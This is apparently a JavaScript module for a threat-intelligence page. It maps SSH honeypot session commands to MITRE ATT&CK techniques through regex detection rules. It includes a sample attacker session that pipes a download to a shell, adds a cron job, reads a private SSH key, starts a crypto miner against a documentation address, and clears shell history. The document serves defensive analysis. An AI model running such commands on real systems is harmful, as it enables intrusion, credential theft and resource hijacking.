// Sessão SSH → ATT&CK (página do projeto Threat Intel) — lógica pura.
// Um subconjunto da tabela "Command → ATT&CK mapping" do sensor
// (honeypot-vps-infra, docs/reference/feed-and-exports.md), com as mesmas
// exclusões: chmod só com bit de execução, cron só quando escreve, a chave
// privada e o histórico só quando se leem/apagam. Qualquer comando num shell
// conta, além disso, como T1059.004; aqui só aparece quando é explícito
// (um download passado a um shell). Sem padrão específico, nenhuma técnica a
// mais: nunca um palpite. IDs e nomes do MITRE ATT&CK Enterprise.

export const TACTICS = [
  { id: 'TA0002', name: 'Execution' },
  { id: 'TA0003', name: 'Persistence' },
  { id: 'TA0005', name: 'Defense Evasion' },
  { id: 'TA0006', name: 'Credential Access' },
  { id: 'TA0007', name: 'Discovery' },
  { id: 'TA0011', name: 'Command and Control' },
  { id: 'TA0040', name: 'Impact' },
];

// chmod: +x, ou modo octal com algum bit de execução (755, 777, 700, 4755);
// nunca 644 ou 600.
function chmodExec(cmd) {
  const m = cmd.match(/\bchmod\s+(?:-\w+\s+)*([ugoa]*[+=][rwxXst]+|[0-7]{3,4})\b/);
  if (!m) return false;
  const mode = m[1];
  if (/^[0-7]+$/.test(mode)) return [...mode.slice(-3)].some((d) => Number(d) & 1);
  return /\+[rwst]*[xX]/.test(mode);
}

const RULES = [
  { id: 'T1082', name: 'System Information Discovery', tactic: 'TA0007', test: (c) => /\buname\b|\/proc\/(?:cpuinfo|meminfo)\b|\blscpu\b/.test(c) },
  // Em posição de comando: "grep id file" não conta.
  { id: 'T1033', name: 'System Owner/User Discovery', tactic: 'TA0007', test: (c) => /(?:^|[;&|(]\s*)(?:whoami|who|id)(?=\s|$|;)/.test(c) },
  { id: 'T1105', name: 'Ingress Tool Transfer', tactic: 'TA0011', test: (c) => /\b(?:wget|curl|tftp)\b[^|;]*\b(?:https?|ftp|tftp):\/\//.test(c) },
  { id: 'T1059.004', name: 'Unix Shell', tactic: 'TA0002', test: (c) => /\b(?:wget|curl)\b[^;]*\|\s*(?:ba|da|z)?sh\b(?!\S)/.test(c) },
  { id: 'T1222.002', name: 'Linux and Mac File and Directory Permissions Modification', tactic: 'TA0005', test: chmodExec },
  // Só escritas: "| crontab -", "crontab ficheiro", "crontab -e", escrever em /etc/cron* ou
  // /var/spool/cron. Nunca "crontab -l" (ler) nem "crontab -r" (apagar).
  { id: 'T1053.003', name: 'Cron', tactic: 'TA0003', test: (c) => /\|\s*crontab\s+-(?=\s|$|\))|\bcrontab\s+(?:-e\b|(?!-)\S)|(?:>|\btee\b|\bcp\b)[^|;]*\/(?:etc\/cron|var\/spool\/cron)/.test(c) },
  // Só a ler a chave privada (não gerá-la, não a .pub).
  { id: 'T1552.004', name: 'Private Keys', tactic: 'TA0006', test: (c) => /(?:\b(?:cat|cp|grep|base64|head|tail|less|more|scp)\b|<|curl\s+-F)[^|;]*\.ssh\/id_(?:rsa|dsa|ecdsa|ed25519)\b(?!\.pub)/.test(c) },
  { id: 'T1496', name: 'Resource Hijacking', tactic: 'TA0040', test: (c) => /\b(?:xmrig|minerd|cpuminer)\b|stratum\+tcp:\/\//.test(c) && !/\b(?:pkill|killall|kill)\b/.test(c) },
  // Só apagar: history -c, HISTFILE/HISTSIZE, rm ou truncar (>) o .bash_history; nunca lê-lo.
  { id: 'T1070.003', name: 'Clear Command History', tactic: 'TA0005', test: (c) => /\bhistory\s+-c\b|\bunset\s+HISTFILE\b|\bHISTFILE=|\bHISTSIZE=0\b|\brm\b[^|;]*\.bash_history|(?:^|[^>])>\s*\S*\.bash_history/.test(c) },
];

/**
 * As técnicas que um comando mostra, pela ordem das regras, sem repetidos.
 * @param {string} command
 * @returns {{ id: string, name: string, tactic: string }[]}
 */
export function techniquesFor(command) {
  const cmd = String(command ?? '');
  return RULES.filter((r) => r.test(cmd)).map(({ id, name, tactic }) => ({ id, name, tactic }));
}

/**
 * A sessão de exemplo: comandos típicos do que um honeypot SSH apanha, com
 * endereços de documentação (RFC 5737, 203.0.113.0/24) e uma chave fictícia.
 */
export const SESSION = [
  'whoami',
  'uname -a',
  'cat /proc/cpuinfo | grep name | wc -l',
  'cd /tmp; ls -la',
  'wget http://203.0.113.7/x.sh',
  'chmod +x x.sh',
  'curl -s http://203.0.113.7/k | sh',
  '(crontab -l; echo "*/5 * * * * /tmp/x.sh") | crontab -',
  'cat ~/.ssh/id_rsa',
  './xmrig -o stratum+tcp://203.0.113.9:3333 -B',
  'history -c',
];

/** Contagem por tática (para a mini-matriz), pela ordem de TACTICS. */
export function tacticTally(commands) {
  const seen = new Map(TACTICS.map((t) => [t.id, new Set()]));
  for (const c of commands) for (const t of techniquesFor(c)) seen.get(t.tactic)?.add(t.id);
  return TACTICS.map((t) => ({ ...t, techniques: [...seen.get(t.id)] }));
}
